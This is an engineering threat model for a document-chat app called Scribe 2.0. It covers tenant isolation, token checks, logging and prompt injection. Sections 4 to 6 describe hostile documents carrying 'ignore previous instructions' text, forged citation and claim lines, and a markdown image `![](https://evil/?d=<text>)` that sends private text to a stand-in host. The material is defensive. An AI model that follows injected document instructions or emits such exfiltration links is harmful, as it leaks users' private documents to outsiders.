# Scribe 2.0 threat model (T27)

Scope: the Next.js app, the Python intelligence service (`/api/py/*`), Postgres, Vercel Blob, and the model providers, as
far as they touch user data.

Status: written after the T27 adversarial suite. Every mitigation below names the test that holds it in place. This is
an engineering review backed by tests, **not** an external penetration test (see section 7).

## 1. Assets

| Asset | Where | Why it matters |
|---|---|---|
| A user's documents: original bytes, blocks, chunks, embeddings | Vercel Blob (private), `source_versions`, `document_blocks`, `chunks`, `chunk_embeddings_*` | The product's whole value; private by definition |
| Quotes and answers derived from documents | `evidence_items.quote`, `chat_messages.parts`, `retrieval_traces.query`, `claim_verifications` | Same sensitivity as the documents. Deleting a conversation deletes all four for it |
| Workspace boundary | `workspaces`, `workspace_id` on every row, RLS policies (INV-1) | One user must never read or change another's data |
| Citation integrity | `[E#]` labels, evidence bundles, claim statuses (INV-9) | A "Verified" badge is a trust claim the UI makes |
| Secrets | `INTERNAL_SERVICE_SECRET`, `CRON_SECRET`, `BLOB_READ_WRITE_TOKEN`, Gemini / Voyage keys, Clerk keys | Mint tokens, read all blobs, spend money |
| Availability and cost | Hobby CPU hours, Gemini / Voyage quotas | A loop or flood costs real money and locks out the owner |

## 2. Trust boundaries

```
 browser ──(Clerk session)──▶ Next.js routes / server actions ──(60 s HS256 token)──▶ Python /api/py/*
                                   │                                                      │
                                   └────────────── Postgres (RLS, scribe_app) ◀───────────┘
 document bytes ─▶ parsers ─▶ chunks ─▶ evidence text ─▶ model prompt ─▶ answer ─▶ verifier ─▶ UI
      (untrusted)                                         (untrusted data inside markers)
 Vercel cron / own tick ──(CRON_SECRET bearer)──▶ /api/internal/ingest/*
 Vercel Blob / Razorpay ──(signed callbacks)──▶ upload-complete / webhooks
```

1. **Browser to Next.js.** Clerk session, resolved to `(userId, workspaceId)` server side (`lib/workspace.ts`). Nothing the browser sends selects a tenant.
2. **Next.js to Python.** An internal token minted per call: `sub`, `wid`, `scope`, `aud=scribe-intel`, 60 s, HS256. The workspace comes from the token only (INV-15).
3. **Python and Next.js to Postgres.** Workspace context via `set_config('app.workspace_id', …, true)` inside each transaction; RLS policies exist (migration 0013). See residual risk R1.
4. **Document content to the model.** The most dangerous boundary. Any document a user uploads, including one an outsider sent them by email, can contain text written by an attacker.
5. **Cron / self-fired ticks to internal routes.** Static bearer secret.
6. **Third-party callbacks.** Vercel Blob upload-complete (signature verified by `handleUpload`), Razorpay (HMAC).

## 3. Attackers

| # | Attacker | Capabilities | Goal |
|---|---|---|---|
| A1 | Another signed-in user | Own workspace, can guess or obtain ids (file, chat, message, evidence, bundle) | Read, change or delete another workspace's data |
| A2 | Document author | Anything inside an uploaded or shared file, including its file name | Make the assistant act on the document instead of the user: leak other data, change tools, fake citations, flip "Verified" |
| A3 | Anonymous internet client | HTTP only | Call internal / cron / Python / webhook endpoints, forge Blob or Razorpay callbacks |
| A4 | Curious operator / log reader | Read access to logs | Recover document text from logs |
| A5 | Compromised provider response | A model or API that returns hostile or malformed output | Break parsing, forge statuses |

Not modelled: a malicious operator with database owner access, a compromised Vercel account, a supply-chain compromise of a dependency.

## 4. Mitigations, invariants and tests

Python tests live in `intelligence/tests/security/` (shared test DB, fake embedder / reranker / verifier, no network). TypeScript tests live in `__tests__/security/`. Fixtures are in `fixtures/adversarial/`: a manifest, six hostile documents and a foreign-workspace secret.

| Threat | Control | INV | Tests |
|---|---|---|---|
| A1 reads another workspace via retrieval | Workspace filter inside every SQL before `LIMIT`; workspace from token | 1, 2, 3, 15 | `test_adversarial_documents.py::test_hostile_queries_and_a_foreign_workspace_in_the_body_never_cross_the_tenant_boundary`, `test_idor_python.py::test_retrieve_source_ids_of_another_workspace_return_nothing`, `test_a_token_for_workspace_b_does_not_see_workspace_a` (existing: `test_rls.py`, `tests/retrieval/test_scoping.py`) |
| A1 guesses an evidence / bundle / message / source id | Reads go through workspace-scoped readers; a foreign id answers exactly like an unknown id (same status, same body) | 8, 15 | `test_idor_python.py` (`evidence_open`, `verify_foreign_bundle_and_message`, `verify_read`, `ingest_source_foreign_source_id`); TS `idor-sweep.test.ts` rows for `evidence/[id]`, `files/[id]/view`, `sources/[id]/versions`, `sources/process-now`, `rag/latest`, `chat`, and every id-taking server action |
| A1 abuses the SQL functions behind routes | `scribe_soft_delete_source` / `scribe_reserve_source_version` match `(workspace, user, source)` | 1 | `test_idor_python.py::test_soft_delete_function_refuses_a_foreign_workspace_or_user`, `test_reserve_version_function_refuses_a_foreign_workspace_or_user` |
| New route or action ships without an access decision | Guard tests read the file system and `proxy.ts` and fail on anything not in `route-table.ts` | - | `route-guard.test.ts` (routes, server actions, public paths), Python `test_token_matrix.py::test_route_table_matches_the_app_exactly` (endpoints and their scopes) |
| A3 calls Python directly | Missing / malformed / expired / wrong-audience / wrong-signature / `alg=none` / other-HMAC / claim-less / wrong-scope / scope-substring tokens are rejected on every endpoint, both URL prefixes | 15 | `test_token_matrix.py` (about 550 parametrised cases) |
| Body claims a workspace | No request model declares a workspace field; bodies carrying `workspace_id`, `wid`, `workspaceId`, `workspace`, `tenant_id` are ignored | 15 | `test_token_matrix.py::test_no_request_model_declares_a_workspace_field`, `test_idor_python.py` (`with_ws` bodies on retrieve, evidence, verify, verify/read), TS `process-now` and `rag/latest` rows |
| A3 calls cron / tick / sweep | `CRON_SECRET` bearer with constant-time compare; no secret configured fails closed; the routes are public in the proxy only because they check it | - | `idor-sweep.test.ts` (internal rows: seven bad-header variants plus unset secret), `proxy-access.test.ts`, existing `cron-auth.test.ts`, `ingest-tick.test.ts` |
| A3 forges Blob or Razorpay callbacks | `handleUpload` signature check and no client-token issuing at that URL; Razorpay HMAC | - | `idor-sweep.test.ts` rows `sources/upload-complete`, `webhooks/razorpay` |
| A2 "ignore previous instructions", fake system prompts, tool-call JSON, orders to reveal other workspaces | Document text is only ever placed between data markers (`<<<` and `>>>` in the chat, `BEGIN/END_EVIDENCE_DATA` for the verifier), the system prompt says it is data, the model has one tool whose scope is fixed server side, the loop is capped at 3 steps | 13 | `adversarial-injection.test.tsx` (context for all six fixtures; one retrieve call, session workspace, fixed body; one-tool guard), `test_adversarial_documents.py` |
| A2 closes the data block / forges a label / forges the gate line | `<<<` and `>>>` runs and `[E#]` are defused in text, file names and headings; labels are issued by Python in order; the gate is computed from the reranker score | 13, 9 | `adversarial-injection.test.tsx::evidence context for …`, `test_adversarial_documents.py::test_labels_are_issued_by_the_server_in_order_whatever_the_document_says`, `test_forged_gate_text_cannot_raise_the_relevance_score` |
| A2 makes the model cite a label that does not exist | Every cited label is checked against the stored bundle of this turn; unknown labels render as invalid and are `INVALID_CITATION`, never sent to the verifier | 9 | `test_injected_quotes_cannot_flip_a_claim_status`, `adversarial-injection.test.tsx::a forged citation never becomes a valid one` |
| A2 flips a claim to VERIFIED | `VERIFIED` is produced in one function from deterministic checks AND a verdict enum; quotes and claims are defused and flattened in the verifier prompt; statuses shown by the UI come only from the service | 9, 13 | `test_injected_quotes_cannot_flip_a_claim_status`, `test_the_verifier_prompt_keeps_every_quote_inside_its_own_data_markers`, `test_claim_text_cannot_forge_extra_claims_or_markers_in_the_prompt`, TS `claim statuses come from the service only`, existing `test_verify.py` |
| A2 hides NUL bytes or corrupt files to wedge ingestion | Parsers strip NUL; corrupt files become permanent `INVALID_DOCUMENT`, not retried | - | `test_hostile_documents_parse.py`, `test_logs_canary.py::test_corrupt_documents_fail_without_leaking_text_to_logs_or_job_rows` |
| A2 makes the answer load a remote image whose URL carries private text (no click needed) | Images in an answer are never rendered, only their alt text; raw HTML stays text. The CSP `img-src` list would also stop it but is report-only (R17) | 13 | `answer-images.test.tsx` |
| A4 reads logs | Only error classes, codes, counts and ids are logged; no query, quote, claim or exception message that can echo input | 13 | `test_logs_canary.py` (retrieve ok / embedding failure / rerank degrade, ingest step, corrupt documents, provider errors that echo the text, evidence open, verify ok / error / timeout, purge), `log-capture.test.ts` |
| A5 sends a hostile verdict or status | Verdicts parsed against an enum and the indexes asked about; unknown statuses become `UNVERIFIED` in the UI parser | 9 | `test_verify.py`, TS `an unknown or injected status string is never shown as a status` |

## 5. Bugs found and fixed by T27

1. **Python service unreachable through Clerk.** `proxy.ts` did not list `/api/py/*`, `/api/internal/ingest/sweep` or `/api/internal/ingest/tick` as public, so Clerk answered the server-to-server calls (retrieval, ingestion ticks and the daily sweep) with 404. These routes are now public and authenticate themselves. Not yet confirmed on a real Vercel deployment.
2. **Forged claim lines in the verifier prompt.** Claim text (model output shaped by documents) was inserted unescaped, so a newline followed by `CLAIM 7 (evidence: E1): …` created a second claim line, and markers could be planted. Claim text is now flattened to one line and defused.
3. **NUL bytes in CSV (and PDF / DOCX text) failed with an INTERNAL error and were retried.** NUL is now stripped at parse time.
4. **`/api/chat` and `/api/files/[id]/view` answered 500 when signed out** (the proxy hides this in production). They now answer 401.
5. **`/api/evidence/[id]` logged a fragment of a malformed Python response**, because V8 quotes part of the body in its JSON error. The parse failure is now caught, and the route answers 502 without logging the message.

### 5a. Security hardening pass (2026-12-16)

1. **Billing verify trusted the client's `planCode`.** A valid signature for a cheap order could activate a dearer plan, another user's order could be redeemed, and a replayed payment re-activated the plan. `/api/billing/verify` now loads the order from Razorpay and requires the order's `notes.userId`, plan, currency and amount (`planAmountMinorUnit`) to match before activating, and claims `verify:<payment_id>` once (`__tests__/billing-verify-binding.test.ts`).
2. **Checkout leaked the gateway's raw error text** in the 500 body. The body is now generic.
3. **Chat accepted a forged transcript of any size.** The client could end the transcript with an assistant turn, inject system turns or send unbounded history. `/api/chat` now requires the last message to be a user turn (400), caps it at 16,000 characters (413), and keeps only user and assistant turns within 40 messages and 60,000 characters (`lib/chat/bound-history.ts`).
4. **No security headers.** Every response now carries `nosniff`, `X-Frame-Options: SAMEORIGIN`, `frame-ancestors 'self'`, a referrer policy, a permissions policy and HSTS, and `X-Powered-By` is off (`next.config.ts`). `SAMEORIGIN`, not `DENY`, because the file viewer iframes `/api/files/[id]/view`.
5. **Vulnerable dependencies.** `npm audit --omit=dev` went from 3 critical and 29 high to 0 critical and 3 high: `next` 16.1.6 → 16.5.1 (request smuggling in rewrites, which `/api/py/*` uses), `@clerk/nextjs` → 6.39.12 (middleware bypass), `drizzle-orm` → 0.45.4, `dompurify` → 3.5.1 and the in-range transitive fixes. The unused `ansi-to-react` and the stale `bun.lock` (npm is the installer in CI and on Vercel) were removed.

### 5b. Final audit (2026-12-23)

1. **An answer could send private text to another server without a click.** Markdown images in an answer were rendered, so a hostile document could make the model write `![](https://evil/?d=<text>)` and the browser would fetch it at once. The CSP did not stop it, because script and image restrictions are report-only. Answers no longer render images.
2. **The first question of a chat travelled in the URL** (`/chat/<id>?q=...`), so it reached server logs and browser history. It is now handed over in session storage.
3. **The CI workflow ran with the default token scope.** It now has `permissions: contents: read`.

## 6. Residual risks (accepted or open)

| # | Risk | Notes / next step |
|---|---|---|
| R1 | **RLS is not FORCEd.** The table owner bypasses policies. `drizzle/deferred/force_rls.sql` is guarded and not journaled. Until the app and Python connect as `scribe_app` (NOBYPASSRLS), tenant isolation rests on the application filters plus `set_config`, which the tests exercise but the database does not enforce for the owner role | Roll out per HANDOVER section 8, then run the deferred script |
| R2 | **The code is ready for restricted-role scoping; the deployment is not switched.** Chat, file, ingestion, version and queue code use transaction-local `scoped()` statements and the Python endpoints run as a non-owner login in local tests (`scripts/test-chat-rls.py`, `scripts/test-python-rls.py`). The deployed runtime still uses the owner connection, and the Python ingest worker, compare and verify paths as `scribe_app` have not been exercised against Neon | Split credentials on the rehearsal branch first (HUMAN_TODO step 12); keep the application predicates as defense in depth. The owner connection is import-restricted to an allow-list by `__tests__/security/db-boundary.test.ts` |
| R3 | **Internal token secret.** One static HS256 secret shared by Next.js and Python, no key id, no rotation procedure. Rotation needs both sides redeployed together (old tokens live 60 s). Anyone with the secret can mint a token for any workspace | Add `kid` and two-key acceptance before real users; keep the secret out of preview builds shared with others |
| R4 | **`/api/py/*` is reachable from the internet.** The only gate is the token. No rate limiting, so a leaked token holder or a flood of invalid tokens costs CPU hours | Vercel firewall rule or a cheap pre-check; Hobby has no WAF |
| R5 | **Prompt injection can still influence prose.** A hostile document can steer what the assistant writes (tone, omissions, a look-alike markdown link such as `[E1](https://evil)`, which renders as an ordinary external link). It cannot change tools, scope, label validity or claim status | Inherent to LLM answering. The verifier and badges are the mitigation, and they only judge cited claims |
| R6 | **The verifier is also an LLM.** An injected quote can make the verifier answer wrongly about the claim that cites it (SUPPORTED instead of UNSUPPORTED). It cannot raise a claim that failed the deterministic checks, and uncited or forged-label claims never reach it | Measure false-VERIFIED rate in T28 |
| R7 | **Answerability gate is only roughly calibrated.** `tau` = 0.654 on the default profile, set on dev (2 of 8 dev unanswerable questions still pass it; 10 unanswerable cases in total, so the rate is indicative). Other profiles keep tau 0.0, so low-relevance evidence is ANSWERABLE there | Mitigated for the default profile (2026-12-15); re-calibrate when the reranker, corpus or profile changes |
| R8 | **Chat history keeps short previews.** `chat_messages.parts` stores what each search found: references, scores and the first 360 characters of a passage, no longer the passages themselves. After a Source is deleted or purged, evidence opening withholds the quote (INV-14), and both delete paths (Python purge and the legacy-engine hard delete) blank `evidence_items.quote` and `rag_trace_chunks.content_preview`. Neither touches the previews in `chat_messages.parts` or the answers themselves: they stay until the conversation is deleted. That deletion also removes the records of its searches (questions, quotes, ranks). Records of the comparison page belong to no conversation and stay, and so do records that a build before 2026-12-26 wrote | Decide: strip the previews at delete/purge time, or document the retention |
| R9 | **The legacy engine (`RETRIEVAL_ENGINE=legacy`, still the default) has none of the evidence controls.** It passes chunk text with the old prompt, and Supermemory can inject memory. The injection suite targets the Python engine | Flip the default after T17, then remove the legacy path |
| R10 | **TS error logging is raw in places.** `internalError`, `console.error("Search error:", error)` and the chat `onFinish` log whole error objects. Database or provider messages can echo SQL fragments or input | Log `error.name` plus an id everywhere; tested only for retrieval, evidence and verification paths |
| R11 | **Blob download trusts the stored URL.** MITIGATED (Opus review fix P2b): `download_private_blob` now refuses anything but `https://<store>.blob.vercel-storage.com` (no userinfo, no other port) before any request is made, and no longer follows redirects, so the blob token cannot be sent to another host through a bad `files.storage_url` or a redirect. Tests: `tests/ingestion/test_errors.py` (suffix, userinfo, port, scheme and redirect cases). Not verified against a live Vercel Blob private URL: if Blob serves private content through a redirect, the download will now fail with a clear non-retryable error and the allowlist or redirect handling must be revisited | Verify once on the preview deploy |
| R12 | **Forged upload-complete callbacks answer 500**, not 4xx. They are refused and complete nothing | Cosmetic |
| R13 | **Indistinguishable-empty instead of 404.** `rag/latest` returns `{trace: null}`, `process-now` returns its normal success body, and read actions return `[]` / `null` for a foreign id. This leaks no existence, but a client cannot tell "not yours" from "none yet" | By design; the sweep pins the behaviour |
| R14 | **Zero-width / look-alike characters.** Defusing matches the exact ASCII marker (`<<<`, `>>>`, `[E<digits>]`). Visually similar Unicode is not rewritten, so a model could be nudged by it, though it still cannot close the real markers or mint a label | Accepted |
| R15 | **Eval-run and compare endpoints do not exist yet** (T29/T30). The guard tests will fail until they are added to the tables | By construction |
| R16 | **The proxy skips `auth.protect()` for any POST with a `next-action` header, `/api/*` included.** Every route handler checks auth itself (the IDOR sweep pins this), so it is a lost layer, not a bypass | Done 2026-12-19: the skip now applies only to non-`/api/` and non-`/trpc` paths, so a `next-action` POST to `/api/*` goes through the normal public-route / `auth.protect()` logic. Tests: `__tests__/security/proxy-access.test.ts` |
| R17 | Script restrictions remain report-only. Framing is enforced. | Enable SCRIBE_NONCE_PREVIEW=true on isolated Vercel Preview to test per-request nonces. Check the browser console during sign-in, upload, theme changes and sandbox checkout. Revisit enforcement after these checks. |
| R18 | **Deferred dependency advisories (found 2026-12-16, revisit by 2027-03-16).** The legacy Supermemory integration now uses tools 3.3.2 with namespace and conversation ID. Verify it with the provider before opting in. Other previously recorded items follow. `csv-parse` (moderate, `columns` path): `lib/ingestion/extract.ts` does not pass `columns`. `drizzle-kit`, `@esbuild-kit/*`, `esbuild` (moderate): dev tooling. `@hono/node-server`, `mermaid`, `katex` (low or moderate, no in-range fix) | Review remaining dependencies at upgrade time |
| R19 | **CI workflow hardening.** Actions are pinned to tags, not SHAs. The token scope is `contents: read` since 2026-12-23 | Pin to SHAs |

## 7. Not covered

- **No external penetration test**, no fuzzing campaign, no formal review of the Vercel, Clerk, Neon, Blob or Razorpay configuration.
- **Hostile file formats that exploit the parsers themselves** (pdfplumber / pdfium, python-docx, decompression bombs): only size, page and row limits and NUL handling are tested, not memory or CPU exhaustion.
- **Denial of service and cost abuse** beyond the documented limits (rate limits, per-user quotas under attack).
- **CSRF and session fixation** (left to Next.js server-action origin checks and Clerk), CORS, cookie flags. Security headers are set and tested since section 5a.
- **Image vulnerabilities and supply chain beyond known advisories.** `npm audit`, `pip-audit` (0 findings on the Python runtime lock) and a gitleaks history scan (no real secrets) were run on 2026-12-16; see section 5a and R18.
- **Real providers**: Gemini and Voyage were never called in these tests (fake embedder, fake reranker, `FakeVerifier`), so the behavior of a real model under injection is not measured. The injection tests prove what the *code* does with hostile text, not that a given model obeys the "data, not instructions" rule.
- **A real Vercel deployment**: the proxy fix for `/api/py/*` and the tick routes is covered by a unit test of `proxy.ts`, not by a deployed preview.
- Multi-user workspaces, roles and sharing (not in P0), billing fraud, Razorpay replay beyond the existing dedupe.

## 8. How to keep this true

- Add every new API route and server action to `__tests__/security/route-table.ts` (and a handler to `idor-sweep.test.ts` if it takes an id) or CI fails.
- Add every new Python endpoint to `ROUTES` in `intelligence/tests/security/test_token_matrix.py`.
- New logging statements must carry ids, codes and counts only; extend `test_logs_canary.py` / `log-capture.test.ts` for the new path.
- New document-derived text that reaches a prompt must pass through `neutralizeEvidenceText` (TS) or `verification.neutralize` (Python) and sit inside data markers.
